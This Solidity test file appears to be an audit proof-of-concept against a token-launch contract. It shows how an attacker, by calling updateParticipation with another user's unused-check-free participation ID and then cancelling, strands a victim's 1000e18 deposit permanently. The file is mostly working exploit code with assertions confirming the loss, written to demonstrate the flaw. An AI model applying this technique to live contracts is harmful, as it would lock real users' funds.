// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_441_L07_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));

        _setupLaunchGroup();
        _fund(attacker);

        bytes32 v1 = "victim-part-1";
        bytes32 v2 = "victim-part-2";
        bytes32 a1 = "attacker-part-1";
        bytes32 victimUserId = "victim-user";
        bytes32 attackerUserId = "attacker-user";

        // Normal state: victim and attacker each hold one participation
        _participate(user1, victimUserId, v1, 1000e18);
        _participate(attacker, attackerUserId, a1, 500e18);

        // Probe before: victim can cancel their own participation
        CancelParticipationRequest memory c1 = _cancelReq(victimUserId, v1, user1);
        vm.prank(user1);
        bool okBefore = _probe(
            "victim_cancel",
            address(launch),
            abi.encodeWithSelector(Launch.cancelParticipation.selector, c1, _signRequest(abi.encode(c1)))
        );
        assertTrue(okBefore, "probe before failed");

        // Victim re-participates with a fresh participation (fresh signature)
        _participate(user1, victimUserId, v2, 1000e18);
        uint256 victimBalAfterParticipate = currency.balanceOf(user1);

        // Attack: updateParticipation never checks that newLaunchParticipationId
        // is unused, so the attacker overwrites the victim's live participation
        // with their own userId/userAddress. Equal token amounts => no transfer.
        UpdateParticipationRequest memory u = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: a1,
            newLaunchParticipationId: v2,
            userId: attackerUserId,
            userAddress: attacker,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.prank(attacker);
        launch.updateParticipation(u, _signRequest(abi.encode(u)));

        // Attacker cancels the (now attacker-owned) participation, recovering
        // their own 500e18 and leaving the victim's 1000e18 deposit stranded.
        CancelParticipationRequest memory c2 = _cancelReq(attackerUserId, v2, attacker);
        vm.prank(attacker);
        launch.cancelParticipation(c2, _signRequest(abi.encode(c2)));

        // Probe after: the victim's cancel of their own fresh participation
        // now reverts (UserIdMismatch) - their funds are permanently locked.
        CancelParticipationRequest memory c3 = _cancelReq(victimUserId, v2, user1);
        vm.prank(user1);
        bool okAfter = _probe(
            "victim_cancel",
            address(launch),
            abi.encodeWithSelector(Launch.cancelParticipation.selector, c3, _signRequest(abi.encode(c3)))
        );
        assertFalse(okAfter, "victim could still cancel");

        // Victim permanently lost their 1000e18 deposit: it sits in the Launch
        // contract with no participation backing it that the victim can cancel
        // or claim a refund on.
        assertEq(currency.balanceOf(user1), victimBalAfterParticipate, "victim balance changed unexpectedly");
        assertTrue(victimBalAfterParticipate < 2000e18, "victim did not lock funds");
        assertEq(
            currency.balanceOf(user1),
            1000e18,
            "victim should hold only 1000e18 after locking 1000e18 in the contract"
        );
        // The stranded 1000e18 remains inside the protocol, unclaimable by the victim.
        assertEq(currency.balanceOf(address(launch)), 1000e18, "locked funds not held by protocol");
        // Attacker made no net profit but destroyed the victim's funds.
        assertEq(currency.balanceOf(attacker), 2000e18, "attacker balance should be unchanged");
    }

    function _fund(address to) private {
        vm.startPrank(admin.addr);
        currency.transfer(to, 2000e18);
        vm.stopPrank();
    }

    function _participate(address who, bytes32 userId, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: who,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(who);
        currency.approve(address(launch), _getCurrencyAmount(r.launchGroupId, r.currency, tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _cancelReq(bytes32 userId, bytes32 partId, address who)
        private
        view
        returns (CancelParticipationRequest memory)
    {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: who,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
